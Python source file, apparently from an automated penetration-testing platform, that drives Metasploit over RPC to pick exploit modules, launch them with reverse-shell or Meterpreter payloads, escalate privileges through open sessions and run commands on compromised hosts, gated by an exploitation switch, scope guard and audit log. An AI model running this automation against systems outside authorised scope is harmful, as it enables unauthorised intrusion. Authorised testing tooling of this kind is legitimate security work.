import os
import re
import time
import logging
from typing import Any, Dict, List, Optional

from app.services.native_exploits import NativeCVEProvider
from app.services.net_utils import allocate_lport, release_lport

logger = logging.getLogger(__name__)

# Modules named after a CVE rather than a product (e.g. *_cve_2024_55964).
_CVE_MODULE_RE = re.compile(r"(?:^|[^a-z])cve[_-]?\d{4}|cve_|_cve\b", re.IGNORECASE)


class MetasploitService:
    """Interface to Metasploit Framework via msfrpcd RPC."""

    # Map common service names to MSF exploit module search terms
    SERVICE_EXPLOIT_MAP = {
        "ssh": ["ssh"],
        "smb": ["smb", "samba", "ms17_010"],
        "netbios-ssn": ["smb", "samba", "netbios"],
        "http": ["http"],
        "https": ["http_ssl", "https"],
        "ftp": ["ftp"],
        "mysql": ["mysql"],
        "mssql": ["mssql"],
        "rdp": ["rdp", "ms终端"],
        "vnc": ["vnc"],
        "telnet": ["telnet"],
        "smtp": ["smtp"],
        "pop3": ["pop3"],
        "imap": ["imap"],
        "snmp": ["snmp"],
    }

    def __init__(self, session_timeout: int = 30):
        self.rpc_host = os.environ.get("MSF_RPC_HOST", "metasploit")
        self.rpc_port = int(os.environ.get("MSF_RPC_PORT", "55553"))
        self.rpc_password = os.environ.get("MSF_RPC_PASSWORD", "penpal_msf_rpc")
        self.rpc_ssl = os.environ.get("MSF_RPC_SSL", "false").lower() == "true"
        self.rpc_username = os.environ.get("MSF_RPC_USERNAME", "msf")
        self.session_timeout = int(session_timeout)
        self._client = None

    def _get_client(self):
        """Get or create MSF RPC client connection."""
        if self._client is not None:
            try:
                self._client.core.version
                return self._client
            except Exception:
                self._client = None

        from pymetasploit3.msfrpc import MsfRpcClient
        logger.info(f"Connecting to msfrpcd at {self.rpc_host}:{self.rpc_port}")
        self._client = MsfRpcClient(
            self.rpc_password,
            server=self.rpc_host,
            port=self.rpc_port,
            ssl=self.rpc_ssl
        )
        return self._client

    def is_available(self) -> bool:
        """Check if msfrpcd is reachable."""
        try:
            client = self._get_client()
            version = client.core.version
            logger.info(f"Metasploit RPC available: {version}")
            return True
        except Exception as e:
            logger.warning(f"Metasploit RPC not available: {e}")
            self._client = None
            return False

    # Product token -> path tokens that legitimately implement it. A module whose
    # path names a *different* known product is not relevant even when the service
    # family matches (e.g. webmin_backdoor is not an Apache exploit).
    PRODUCT_PATH_ALIASES = {
        "apache": ("apache", "httpd"),
        "httpd": ("apache", "httpd"),
        "openssh": ("openssh",),
        "openssh-server": ("openssh",),
        "samba": ("samba", "smb"),
        "smbd": ("samba", "smb"),
        "postgresql": ("postgres", "postgresql", "pg"),
        "postgres": ("postgres", "postgresql", "pg"),
        "mysql": ("mysql", "mariadb"),
        "mariadb": ("mysql", "mariadb"),
        "miniserv": ("webmin", "miniserv"),
        "webmin": ("webmin", "miniserv"),
        "caddy": ("caddy",),
        "gsoap": ("gsoap",),
        "soap": ("soap", "gsoap"),
        "nginx": ("nginx",),
        "iis": ("iis", "web_app"),
        "apache-tomcat": ("tomcat",),
        "tomcat": ("tomcat",),
        "microsoft": ("smb", "windows", "ms17", "ms08"),
        "microsoft-windows": ("smb", "windows", "ms17", "ms08"),
        "windows": ("windows", "smb", "ms17", "ms08"),
    }

# Words that describe HOW a module works, or which platform/service family it
    # lives in - never evidence of which product it targets.
    _NEUTRAL_TOKENS = frozenset({
        "exploit", "multi", "windows", "linux", "android", "osx", "bsd", "solaris",
        "local", "rce", "exec", "execution", "cmd", "command", "shell", "sh",
        "backdoor", "upload", "download", "traversal", "lfi", "rfi", "dos",
        "overflow", "auth", "key", "keys", "unauth", "unauthenticated", "login",
        "priv", "privesc", "escalate", "escalation", "dropper", "bind", "reverse",
        "payload", "script", "handler", "generic", "auxiliary", "scanner", "server",
        "client", "http", "https", "www", "web", "ssh", "smb", "ftp", "telnet",
        "mysql", "mssql", "rdp", "vnc", "smtp", "pop3", "imap", "snmp", "ldap",
        "webapp", "app", "api", "gateway", "proxy", "service", "daemon", "port",
        "inject", "injection", "file", "files", "write", "read", "code", "run",
        "arb", "remote", "stack", "heap", "null", "type", "conf", "config",
        "test", "module", "demo", "example", "sandbox", "cve", "msf", "bug",
        "issue", "patch", "update", "version", "info", "leak", "disclosure",
    })

    # Product names Metasploit commonly embeds in module paths. Only these are
    # used to *reject* a module, so an unrecognised name word never causes a
    # false negative - we need positive evidence of a different product.
    _KNOWN_PRODUCT_TOKENS = frozenset({
        "apache", "nginx", "tomcat", "iis", "jetty", "weblogic", "jboss",
        "websphere", "glassfish", "webmin", "icecast", "samba", "openssh",
        "dropbear", "telnetd", "zabbix", "jenkins", "confluence", "jira",
        "solr", "hadoop", "spark", "php", "wordpress", "joomla", "drupal",
        "moodle", "grafana", "elasticsearch", "mongodb", "redis", "postgres",
        "postgresql", "oracle", "vmware", "citrix", "docker", "kubernetes",
        "exchange", "owa", "cups", "avaya", "asterisk", "horde", "roundcube",
        "mailman", "awstats", "miniupnpc", "varnish", "tengine", "resin",
        "hazelcast", "activemq", "rabbitmq", "haproxy", "squid", "sonarqube",
        "rundeck", "netdata", "cacti", "icinga", "nagios", "phpunit",
        "phpmyadmin", "fastjson", "shiro", "struts", "spring", "mercurial",
        "solarwinds", "zyxel", "airflow", "appsmith", "sourcegraph", "horde",
        "webdav", "twig", "symfony", "laravel", "codeigniter", "yii", "typo3",
        "drupal7", "moodle2", "horde2", "gitlab", "gitea", "artifactory",
        "nexus", "sonatype", "tomcat7", "tomcat8", "tomcat9", "jmx", "jndi",
        "fastcgi", "mod_dav", "mod_cgi", "ws_", "cve_", "multi_",
    })

    @staticmethod
    def _module_path_tokens(module_name: str) -> set:
        """Split a module fullname into lowercase path/name tokens."""
        parts = (module_name or "").lower().split("/")
        tokens = set()
        for part in parts:
            for chunk in re.split(r"[^a-z0-9]+", part):
                if chunk:
                    tokens.add(chunk)
        return tokens

    @classmethod
    def _product_hint_tokens(cls, module_name: str) -> set:
        """Recognised product names embedded in a module path."""
        return cls._module_path_tokens(module_name) & cls._KNOWN_PRODUCT_TOKENS

    @classmethod
    def _product_tokens(cls, product: str) -> set:
        """Every path token that legitimately names this product."""
        prod = (product or "").strip().lower()
        tokens = set()
        aliases = cls.PRODUCT_PATH_ALIASES.get(prod, ())
        for alias in tuple(aliases) + (prod,):
            for chunk in re.split(r"[^a-z0-9]+", alias):
                if chunk:
                    tokens.add(chunk)
        return tokens

    _WEB_SERVICES = frozenset({"http", "https", "http-proxy", "www", "web", "http-alt"})

    # Service family -> path tokens that belong to that family.
    _SERVICE_FAMILY_TOKENS = {
        "web": frozenset({"http", "webapp", "www"}),
        "ssh": frozenset({"ssh"}),
        "smb": frozenset({"smb", "samba"}),
        "ftp": frozenset({"ftp"}),
        "db": frozenset({"mysql", "postgres", "postgresql", "mssql", "oracle", "mongodb"}),
        "mail": frozenset({"smtp", "pop3", "imap"}),
    }

    _SERVICE_TO_FAMILY = {
        "http": "web", "https": "web", "http-proxy": "web", "www": "web", "web": "web",
        "ssh": "ssh", "netbios-ssn": "smb", "microsoft-ds": "smb", "smb": "smb",
        "samba": "smb", "ftp": "ftp",
        "mysql": "db", "mssql": "db", "postgres": "db", "postgresql": "db",
        "smtp": "mail", "pop3": "mail", "imap": "mail",
    }

    @classmethod
    def _service_family_matches(cls, module_name: str, service_name: str) -> bool:
        """True when a module's path family is compatible with the detected service."""
        svc = (service_name or "").strip().lower()
        family = cls._SERVICE_TO_FAMILY.get(svc)
        if family is None:
            return True
        expected = cls._SERVICE_FAMILY_TOKENS[family]
        tokens = cls._module_path_tokens(module_name)
        if not tokens & expected:
            return False
        # A web module must not also belong to a different daemon family.
        other_families = set(cls._SERVICE_FAMILY_TOKENS) - {family, "web"}
        for other in other_families:
            if tokens & cls._SERVICE_FAMILY_TOKENS[other]:
                return False
        return True

    @classmethod
    def module_matches_product(cls, module_name: str, product: str, service_name: str = "") -> bool:
        """Return True when a module plausibly targets the detected product.

        The rule differs by service family, because "which product is this" means
        different things for a daemon versus a web front end:

        * Daemon services (ssh, smb, ftp, ...) resolve to one product, so a module
          must positively name it. This is what stops alienvault/cisco/quantum
          modules being offered against OpenSSH.
        * Web services can be fronting any application, so a legitimate exploit is
          often named after the application rather than the server. We reject only
          on positive evidence of a different server product - never for simply
          omitting the server's name.
        """
        allowed_tokens = cls._product_tokens(product)
        recognised_product = bool(allowed_tokens & cls._KNOWN_PRODUCT_TOKENS)

        if not allowed_tokens or not recognised_product:
            # We cannot place the running product, so we cannot contradict it.
            # Staying permissive here keeps unknown/un-catalogued products from
            # silently losing legitimate candidates.
            return True

        module_tokens = cls._module_path_tokens(module_name)
        if module_tokens & allowed_tokens:
            return True

        # A CVE in the module name is applicability evidence, but only when the
        # module is for the same service family. CVE-named app exploits still live
        # under http/ and must not be offered against ssh/smb daemons.
        if _CVE_MODULE_RE.search(module_name or ""):
            return cls._service_family_matches(module_name, service_name)

        # Positive evidence that this module targets some other product.
        if cls._product_hint_tokens(module_name) - allowed_tokens:
            return False

        if not recognised_product:
            # We cannot place the running product, so we cannot contradict it.
            return True

        svc = (service_name or "").strip().lower()
        if svc in cls._WEB_SERVICES:
            # A web front end may be serving any application.
            return True

        # Non-web daemon with a known product: require a positive match.
        return False

    # Map service names to MSF module path hints for targeted search
    SERVICE_PATH_MAP = {
        "ssh": "ssh",
        "smb": "smb",
        "netbios-ssn": "smb",
        "microsoft-ds": "smb",
        "ftp": "ftp",
        "mysql": "mysql",
        "mssql": "mssql",
        "rdp": "rdp",
        "ms-wbt-server": "rdp",
        "vnc": "vnc",
        "telnet": "telnet",
        "smtp": "smtp",
        "pop3": "pop3",
        "imap": "imap",
        "snmp": "snmp",
    }

    def search_exploits(self, service_name: str, product: str = "", version: str = "") -> List[Dict[str, Any]]:
        """Search for exploit modules matching a service, ranked by relevance."""
        client = self._get_client()
        svc = service_name.lower()

        queries = []

        # 1) Product-specific search (most relevant)
        if product:
            prod = product.split()[0].lower()
            queries.append(f"type:exploit {prod}")

        # 2) Path-based search for known services
        if svc in self.SERVICE_PATH_MAP:
            queries.append(f"type:exploit path:{self.SERVICE_PATH_MAP[svc]}")

        # 3) HTTP gets a platform-restricted search
        if svc in ("http", "https", "http-proxy"):
            queries.append("type:exploit path:http platform:linux")
            queries.append("type:exploit path:webapp platform:linux")

        # 4) Fallback: service name
        if svc not in ("http", "https", "http-proxy"):
            queries.append(f"type:exploit {svc}")

        all_exploits = []
        seen = set()

        for query in queries:
            try:
                results = client.modules.search(query)
                for mod in results:
                    mod_name = mod.get("fullname", mod.get("name", ""))
                    if not mod_name or mod_name in seen:
                        continue
                    # Only keep confirmed-existing exploit modules
                    if not mod_name.startswith("exploit/"):
                        continue
                    # Skip local privilege-escalation modules (we exploit remotely)
                    if "/local/" in mod_name:
                        continue
                    # Skip modules that clearly target a different product than the
                    # one detected on this port (e.g. webmin_backdoor vs Apache).
                    if not self.module_matches_product(mod_name, product, service_name):
                        continue
                    seen.add(mod_name)
                    all_exploits.append({
                        "module": mod_name,
                        "name": mod.get("name", ""),
                        "description": (mod.get("description") or "")[:200],
                        "rank": mod.get("rank", "normal"),
                        "disclosed": mod.get("disclosure_date", ""),
                        "service": service_name,
                    })
            except Exception as e:
                logger.warning(f"Search failed for '{query}': {e}")

            # Stop early once we have enough good candidates
            if len(all_exploits) >= 30:
                break

        # Rank: higher rank + has "rce"/"exec"/"backdoor" in name first
        rank_order = {"excellent": 0, "great": 1, "good": 2, "normal": 3, "average": 4, "low": 5, "manual": 6}
        def sort_key(e):
            name = e["module"].lower()
            boost = 0 if any(k in name for k in ("rce", "exec", "backdoor", "upload", "traversal")) else 1
            return (boost, rank_order.get(str(e.get("rank", "")).lower(), 3), e["module"])
        all_exploits.sort(key=sort_key)

        return all_exploits

    def run_exploit(
        self,
        module_name: str,
        target_ip: str,
        target_port: int,
        payload_type: str = "auto",
        lhost: str = "0.0.0.0",
        lport: int = 4444,
        extra_options: Optional[Dict[str, str]] = None,
    ) -> Dict[str, Any]:
        """Policy gate and evidence row around every exploit execution.

        Every caller - the exploit page, a scan's adaptation loop, a re-opened
        session, a swarm bot - funnels through here, so the master switch and
        the scope guard cannot be bypassed by adding a new route.  A blocked
        attempt is recorded too, because "we tried and policy stopped it" is
        also evidence.
        """
        from app.services.policy import get_scan_config, exploit_enabled, audit
        from app.services.scope_guard import ScopeGuard

        scan_config = get_scan_config()
        blocked = {
            "module": module_name,
            "target": target_ip,
            "port": target_port,
            "payload_type": payload_type,
            "status": "blocked",
            "output": "",
            "session_id": None,
            "session_type": None,
        }
        if not exploit_enabled(scan_config):
            blocked["output"] = "Exploitation is disabled. Only the operator can enable dawn.exploit in Dawn settings."
            audit("policy", "exploit_block", target=str(target_ip), module=module_name,
                  payload=payload_type, port=target_port, reason="exploitation disabled")
            return blocked
        verdict = ScopeGuard(scan_config).check(str(target_ip))
        if not verdict.get("allowed"):
            blocked["output"] = f"Scope guard blocked target: {verdict.get('reason')}"
            audit("policy", "exploit_block", target=str(target_ip), module=module_name,
                  payload=payload_type, port=target_port, reason=verdict.get("reason"))
            return blocked

        result = self._run_exploit(
            module_name, target_ip, target_port, payload_type, lhost, lport, extra_options
        )
        audit("dawn", "exploit_run", target=str(target_ip), module=module_name,
              payload=payload_type, port=target_port, lhost=lhost, lport=lport,
              outcome=result.get("status"), session_id=result.get("session_id"))
        return result

    def _run_exploit(
        self,
        module_name: str,
        target_ip: str,
        target_port: int,
        payload_type: str = "auto",
        lhost: str = "0.0.0.0",
        lport: int = 4444,
        extra_options: Optional[Dict[str, str]] = None,
    ) -> Dict[str, Any]:
        """Run an exploit module and return results.

        payload_type can be:
          - 'auto': pick best payload based on module
          - 'reverse_tcp': reverse shell
          - 'meterpreter': meterpreter session
          - 'none': no payload (for check modules)
        """
        client = self._get_client()
        result = {
            "module": module_name,
            "target": target_ip,
            "port": target_port,
            "payload_type": payload_type,
            "status": "failed",
            "output": "",
            "session_id": None,
            "session_type": None,
        }

        try:
            exploit = client.modules.use("exploit", module_name)
            if isinstance(exploit, bool) or exploit is None:
                result["status"] = "error"
                result["output"] = f"Module not found: {module_name}"
                logger.warning(f"Module not found: {module_name}")
                return result

            # Get the module's valid option names so we only set real options
            try:
                valid_options = set(exploit.options) if exploit.options else set()
            except Exception:
                valid_options = set()

            def set_opt(target, key, val):
                if valid_options and key not in valid_options:
                    return False
                try:
                    target[key] = val
                    return True
                except Exception:
                    return False

            set_opt(exploit, "RHOSTS", target_ip)
            if "RPORT" in valid_options or target_port:
                set_opt(exploit, "RPORT", target_port)
            # Only set LHOST on the exploit if the module actually accepts it
            if "LHOST" in valid_options:
                set_opt(exploit, "LHOST", lhost)

            # Nmap's default FTP scripts can trigger this backdoor before the
            # exploit phase, leaving port 6200 open and causing AutoCheck to abort.
            if module_name == "exploit/unix/ftp/vsftpd_234_backdoor":
                set_opt(exploit, "ForceExploit", True)

            if extra_options:
                for key, val in extra_options.items():
                    if key in ("LHOST", "LPORT", "RHOST", "RHOSTS", "RPORT"):
                        continue
                    set_opt(exploit, key, val)

            try:
                sessions_before = set((client.sessions.list or {}).keys())
            except Exception:
                sessions_before = set()

            # Determine payload
            payload = None
            payload_name = None
            if payload_type != "none":
                try:
                    available_payloads = exploit.targetpayloads()
                except Exception:
                    available_payloads = []
                payload_name = self._select_payload(available_payloads, payload_type, module_name)
                if payload_name:
                    try:
                        payload = client.modules.use("payload", payload_name)
                        if not isinstance(payload, bool) and payload is not None:
                            # interact / bind payloads have no LHOST — skip quietly
                            for opt, val in (("LHOST", lhost), ("LPORT", lport)):
                                try:
                                    payload[opt] = val
                                except Exception:
                                    pass
                        else:
                            payload = None
                    except Exception:
                        payload = None

            # Execute
            logger.info(f"Running exploit: {module_name} against {target_ip}:{target_port}")
            execution = None
            try:
                if payload:
                    execution = exploit.execute(payload=payload)
                    result["payload"] = payload_name
                else:
                    execution = exploit.execute()
                    result["payload"] = "none"
            except Exception as e:
                result["status"] = "error"
                result["output"] = f"Execute failed: {str(e)[:500]}"
                logger.error(f"Exploit execute failed: {module_name} - {e}")
                return result

            execution = execution if isinstance(execution, dict) else {}
            job_id = execution.get("job_id")
            execution_uuid = execution.get("uuid")
            logger.info(
                "Exploit job started: module=%s job_id=%s uuid=%s",
                module_name,
                job_id,
                execution_uuid,
            )

            # Wait for session (configurable)
            time.sleep(2)
            attempts = max(1, int(self.session_timeout / 2))
            for _ in range(attempts):
                try:
                    sessions = client.sessions.list
                    if isinstance(sessions, dict):
                        matches = []
                        for sid, sinfo in sessions.items():
                            try:
                                if sid in sessions_before or not isinstance(sinfo, dict):
                                    continue
                                via = sinfo.get("via_exploit")
                                if via and via != module_name:
                                    continue
                                if isinstance(sinfo, dict):
                                    host = sinfo.get("target_host", "")
                                    info = sinfo.get("info", "")
                                    if host == target_ip or (isinstance(info, str) and target_ip in info):
                                        matches.append((sid, sinfo))
                            except Exception:
                                continue
                        if matches:
                            usable_matches = []
                            session_proofs = {}
                            for sid, sinfo in matches:
                                if str(sinfo.get("type", "")).lower() == "shell":
                                    try:
                                        shell = client.sessions.session(sid)
                                        shell.write("id")
                                        time.sleep(2)
                                        output = str(shell.read() or "")[:1500]
                                        if output.strip():
                                            session_proofs[str(sid)] = output.strip()
                                    except Exception:
                                        # A session can be live before its shell stream
                                        # returns output; preserve it for operator attach.
                                        pass
                                usable_matches.append((sid, sinfo))
                            if usable_matches:
                                sid, sinfo = usable_matches[0]
                                result["session_id"] = sid
                                result["session_ids"] = [item[0] for item in usable_matches]
                                result["session_type"] = sinfo.get("type", "unknown")
                                result["session_verified"] = any(
                                    "uid=" in proof.lower() for proof in session_proofs.values()
                                )
                                result["session_proofs"] = session_proofs
                                proof_text = session_proofs.get(str(sid), "")
                                result["status"] = "success"
                                result["output"] = (
                                    f"Session {sid} opened ({sinfo.get('type', 'unknown')})"
                                    + (f"; read-only identity: {proof_text}" if proof_text else "")
                                )
                                logger.info(
                                    "Usable sessions opened: %s (%s)",
                                    result["session_ids"],
                                    sinfo.get("type"),
                                )
                                return result
                except Exception:
                    pass
                time.sleep(2)

            result["status"] = "no_session"
            diagnostics = []
            if job_id is not None:
                diagnostics.append(f"job_id={job_id}")
            if execution_uuid:
                diagnostics.append(f"uuid={execution_uuid}")
                try:
                    job_result = client.jobs.info_by_uuid(execution_uuid)
                    if job_result:
                        diagnostics.append(f"job_result={str(job_result)[:1200]}")
                except Exception as e:
                    diagnostics.append(f"job_result_unavailable={str(e)[:200]}")

            try:
                sessions = client.sessions.list
                if isinstance(sessions, dict) and sessions:
                    active = [
                        f"{sid}:{info.get('type', 'unknown')}@{info.get('target_host') or info.get('tunnel_peer', 'unknown')}"
                        for sid, info in sessions.items()
                        if isinstance(info, dict)
                    ]
                    if active:
                        diagnostics.append(f"active_sessions={', '.join(active)[:500]}")
            except Exception as e:
                diagnostics.append(f"session_list_unavailable={str(e)[:200]}")

            result["output"] = "Exploit ran but no matching session was established"
            if diagnostics:
                result["output"] += "; " + "; ".join(diagnostics)
            logger.warning("Exploit ended without a matching session: %s", result["output"])

        except Exception as e:
            result["status"] = "error"
            result["output"] = str(e)[:2000]
            logger.error(f"Exploit failed: {module_name} - {e}")

        return result

    def run_session_exploit(
        self, module_name: str, session_id: str, target_ip: str,
        lhost: str, lport: int, expected_cve: str,
    ) -> Dict[str, Any]:
        """Run an operator-approved local exploit through an active SESSION option."""
        result = {
            "module": module_name, "target": target_ip, "port": "local",
            "session_id": str(session_id), "cve_ids": [expected_cve],
            "status": "error", "execution_provider": "metasploit-local-session",
            "session_ids": [], "output": "",
        }
        if not module_name.startswith("exploit/") or "/local/" not in module_name:
            result["output"] = "Only Metasploit local exploit modules are accepted."
            return result

        try:
            client = self._get_client()
            session_id = str(session_id)
            session_info = (client.sessions.list or {}).get(session_id)
            if not isinstance(session_info, dict):
                result["status"] = "expired_session"
                result["output"] = "The approval session is no longer active."
                return result
            if str(session_info.get("target_host", "")) != str(target_ip):
                result["output"] = "The session host no longer matches the scope-validated target."
                return result
            if str(session_info.get("type", "")).lower() not in ("shell", "meterpreter"):
                result["status"] = "unsupported_session_type"
                result["output"] = "Local escalation requires a shell or Meterpreter session."
                return result

            info = client.call("module.info", ["exploit", module_name])
            if not isinstance(info, dict) or info.get("error"):
                result["output"] = str((info or {}).get("error_message", "Metasploit module metadata unavailable"))[:500]
                return result
            module_options = info.get("options", {})
            if not isinstance(module_options, dict) or "SESSION" not in module_options:
                result["output"] = "This module does not accept an existing SESSION."
                return result
            refs = info.get("references", []) or []
            expected_cve = self.normalize_cve_id(expected_cve)
            has_exact_ref = any(
                isinstance(ref, (list, tuple)) and len(ref) >= 2
                and str(ref[0]).upper() == "CVE"
                and self.normalize_cve_id(f"CVE-{ref[1]}") == expected_cve
                for ref in refs
            )
            if not expected_cve or not has_exact_ref:
                result["output"] = "Module no longer has the exact approved CVE reference."
                return result

            compatible = client.call("module.compatible_payloads", [module_name])
            payloads = compatible.get("payloads", []) if isinstance(compatible, dict) else []
            payload_name = self._select_payload(payloads, "meterpreter", module_name)
            if not payload_name:
                payload_name = self._select_payload(payloads, "auto", module_name)
            if not payload_name:
                result["status"] = "no_compatible_payload"
                result["output"] = "No compatible payload was returned for this local module."
                return result

            options = {
                name: meta.get("default")
                for name, meta in module_options.items()
                if isinstance(meta, dict) and meta.get("default") is not None
            }
            options["SESSION"] = int(session_id) if session_id.isdigit() else session_id
            options["PAYLOAD"] = payload_name
            options["LHOST"] = lhost
            options["LPORT"] = str(lport)
            if "AutoCheck" in module_options:
                options["AutoCheck"] = True
            if "ForceExploit" in module_options:
                options["ForceExploit"] = False
            if "TARGET" in module_options:
                options["TARGET"] = info.get("default_target", 0)

            missing = [
                name for name, meta in module_options.items()
                if isinstance(meta, dict) and meta.get("required")
                and name not in options
            ]
            if missing:
                result["status"] = "missing_options"
                result["output"] = "Required local module options need operator configuration: " + ", ".join(missing)
                return result

            before = set((client.sessions.list or {}).keys())
            execution = client.call("module.execute", ["exploit", module_name, options])
            if not isinstance(execution, dict) or execution.get("error") or execution.get("job_id") is None:
                result["status"] = "execute_error"
                result["output"] = str(execution)[:1000]
                return result
            result["job_id"] = execution.get("job_id")
            result["execution_uuid"] = execution.get("uuid")

            deadline = time.monotonic() + self.session_timeout
            while time.monotonic() < deadline:
                sessions = client.sessions.list or {}
                new_sessions = [
                    (sid, sinfo) for sid, sinfo in sessions.items()
                    if sid not in before and isinstance(sinfo, dict)
                    and str(sinfo.get("target_host", "")) == str(target_ip)
                    and sinfo.get("via_exploit") == module_name
                ]
                if new_sessions:
                    result["session_ids"] = [str(sid) for sid, _ in new_sessions]
                    result["session_id"] = result["session_ids"][0]
                    result["session_type"] = new_sessions[0][1].get("type", "unknown")
                    result["status"] = "session_obtained"
                    result["output"] = f"Approved local module opened session(s) {', '.join(result['session_ids'])}"
                    for sid, sinfo in new_sessions:
                        identity = ""
                        if str(sinfo.get("type", "")).lower() == "shell":
                            identity = self.verify_session(sid).get("output", "")
                        elif str(sinfo.get("type", "")).lower().startswith("meterpreter"):
                            try:
                                identity = str(client.sessions.session(sid).runsingle("getuid") or "")[:1000]
                            except Exception:
                                identity = ""
                        if "uid=0" in identity.lower() or "root" in identity.lower():
                            result["status"] = "success"
                            result["privilege_escalated"] = True
                            result["evidence"] = identity
                            break
                    return result
                time.sleep(2)

            # Some local modules elevate the existing session in place.
            identity = ""
            if str(session_info.get("type", "")).lower() == "shell":
                identity = self.verify_session(session_id).get("output", "")
            elif str(session_info.get("type", "")).lower().startswith("meterpreter"):
                try:
                    identity = str(client.sessions.session(session_id).runsingle("getuid") or "")[:1000]
                except Exception:
                    identity = ""
            if "uid=0" in identity.lower() or "server username: root" in identity.lower():
                result["status"] = "success"
                result["privilege_escalated"] = True
                result["evidence"] = identity
            else:
                result["status"] = "no_session"
                result["output"] = "Local module completed without a new session or verified root identity."
                try:
                    job_result = client.jobs.info_by_uuid(result.get("execution_uuid"))
                    if job_result:
                        result["job_result"] = str(job_result)[:1200]
                except Exception:
                    pass
            return result
        except Exception as e:
            result["status"] = "error"
            result["output"] = str(e)[:1000]
            logger.exception("Approved local session exploit failed: %s", module_name)
            return result

    def _select_payload(self, available_payloads: list, preference: str, module_name: str) -> Optional[str]:
        """Select the best, most reliable payload from available options."""
        if not available_payloads:
            return None

        pref = (preference or "auto").strip()
        # Exact preference name (e.g. "cmd/unix/interact") wins if available;
        # interact is also forced-allowed (vsftpd_234 documents it even when
        # targetpayloads() omits it).
        if pref and pref not in ("auto", "none"):
            if pref in available_payloads:
                return pref
            if pref.endswith("/interact"):
                return pref
            for p in available_payloads:
                if p.endswith(pref) or pref.endswith(p.split("/", 1)[-1]):
                    return p

        # Exclude exotic / unreliable stagers
        def is_reliable(p):
            bad = ("cmd/", "/ftp/", "generic/", "aws_ssm", "bind_", "ncat", "python/", "nodejs/")
            return not any(b in p for b in bad)

        pool = [p for p in available_payloads if is_reliable(p)] or list(available_payloads)

        # cmd-only modules (backdoors / command injection): every payload is a
        # shell one-liner. Prefer portable unix reverse shells over arch-specific
        # FTP stagers (aarch64/arm/mips fail on x86_64 targets).
        if pool and all(p.startswith("cmd/") or p.startswith("generic/") for p in pool):
            preferred = (
                "cmd/unix/reverse_python",
                "cmd/unix/reverse_bash",
                "cmd/unix/reverse",
                "cmd/linux/http/x64/meterpreter_reverse_tcp",
                "cmd/linux/http/x86/meterpreter_reverse_tcp",
                "generic/shell_reverse_tcp",
            )
            for name in preferred:
                if name in pool:
                    return name
            for p in pool:
                if "/unix/reverse" in p and "python" in p:
                    return p
            for p in pool:
                if ("x64/" in p or "x86/" in p) and "reverse" in p and "/ftp" not in p:
                    return p
            for p in pool:
                if "reverse" in p and "/ftp" not in p and "/tftp" not in p:
                    return p
            return pool[0]

        # Preference order: full-featured reverse TCP payloads, arch-preferring x64
        prefer_arch = ["x64/", "x86_64/", "x86/"]
        shell_types = ["meterpreter/reverse_tcp", "shell/reverse_tcp", "meterpreter_reverse_tcp"]

        candidates = []
        if preference == "meterpreter":
            candidates = ["meterpreter/reverse_tcp", "meterpreter_reverse_tcp"]
        elif preference == "reverse_tcp":
            candidates = ["shell/reverse_tcp", "meterpreter/reverse_tcp"]

        # Build an ordered list of substrings to search for
        search_orders = [
            ["meterpreter/reverse_tcp", "shell/reverse_tcp"],   # best general
            ["meterpreter_reverse_tcp", "shell_reverse_tcp"],
            [w + "meterpreter/reverse_tcp" for w in prefer_arch],
            [w + "shell/reverse_tcp" for w in prefer_arch],
        ]

        for order in search_orders:
            for needle in order:
                for p in pool:
                    if needle in p:
                        return p

        # Fall back to any reverse payload, then any at all
        for p in pool:
            if "reverse" in p:
                return p
        return pool[0]

    def get_sessions(self) -> List[Dict[str, Any]]:
        """List active Metasploit sessions."""
        client = self._get_client()
        sessions = []
        try:
            for sid, info in client.sessions.list.items():
                sessions.append({
                    "id": sid,
                    "type": info.get("type", ""),
                    "info": info.get("info", ""),
                    "target_host": info.get("target_host", ""),
                    "session_host": info.get("session_host", ""),
                    "session_port": info.get("session_port", ""),
                    "lhost": info.get("lhost", ""),
                    "lport": info.get("lport", ""),
                    "uuid": info.get("uuid", ""),
                    "via_exploit": info.get("via_exploit", ""),
                    "via_payload": info.get("via_payload", ""),
                    "via": info.get("via", {}),
                })
        except Exception as e:
            logger.error(f"Failed to list sessions: {e}")
        return sessions

    def send_command(self, session_id: str, command: str) -> str:
        """Send a command to an active session."""
        client = self._get_client()
        try:
            shell = client.sessions.session(str(session_id))
            shell.write(command)
            time.sleep(2)
            output = shell.read()
            return output[:5000]
        except Exception as e:
            return f"Error: {e}"

    def verify_session(self, session_id: str) -> Dict[str, Any]:
        """Run a fixed, read-only identity check in an active shell session."""
        client = self._get_client()
        sid = str(session_id)
        info = (client.sessions.list or {}).get(sid)
        if not isinstance(info, dict):
            return {"verified": False, "status": "expired", "session_id": sid}
        if str(info.get("type", "")).lower() != "shell":
            return {
                "verified": False,
                "status": "unsupported_session_type",
                "session_id": sid,
                "session_type": info.get("type", "unknown"),
                "target_host": info.get("target_host", ""),
            }
        try:
            shell = client.sessions.session(sid)
            marker = "__DAWN_VERIFY_END__"
            shell.write("id; printf '\\n" + marker + "\\n'")
            chunks = []
            deadline = time.monotonic() + 5
            while time.monotonic() < deadline:
                chunk = shell.read()
                if chunk:
                    chunks.append(str(chunk))
                    if marker in "".join(chunks):
                        break
                time.sleep(0.2)
            output = "".join(chunks).replace(marker, "").strip()[:1500]
            return {
                "verified": "uid=" in output,
                "status": "verified" if "uid=" in output else "no_identity_output",
                "session_id": sid,
                "session_type": info.get("type", "shell"),
                "target_host": info.get("target_host", ""),
                "output": output,
            }
        except Exception as e:
            return {"verified": False, "status": "error", "session_id": sid,
                    "error": str(e)[:300]}

    def collect_session_facts(self, session_id: str) -> Dict[str, Any]:
        """Collect a bounded, read-only host identity snapshot from a shell."""
        client = self._get_client()
        sid = str(session_id)
        info = (client.sessions.list or {}).get(sid)
        if not isinstance(info, dict):
            return {"status": "expired", "session_id": sid}
        if str(info.get("type", "")).lower() != "shell":
            return {
                "status": "unsupported_session_type",
                "session_id": sid,
                "session_type": info.get("type", "unknown"),
            }
        command = "id; uname -srmo 2>/dev/null; cat /etc/os-release 2>/dev/null; ip -brief address 2>/dev/null; ip route 2>/dev/null"
        output = self.send_command(sid, command)[:3500]
        kernel = ""
        os_name = ""
        identity = ""
        uid = None
        for line in output.splitlines():
            text = line.strip()
            if "uid=" in text and not identity:
                identity = text[:300]
                try:
                    uid = int(text.split("uid=", 1)[1].split("(", 1)[0].split()[0])
                except (ValueError, IndexError):
                    uid = None
            if text.startswith("Linux ") and not kernel:
                parts = text.split()
                kernel = parts[1] if len(parts) > 1 else text[:200]
            if text.startswith("PRETTY_NAME=") and not os_name:
                os_name = text.split("=", 1)[1].strip().strip('"')[:200]
        return {
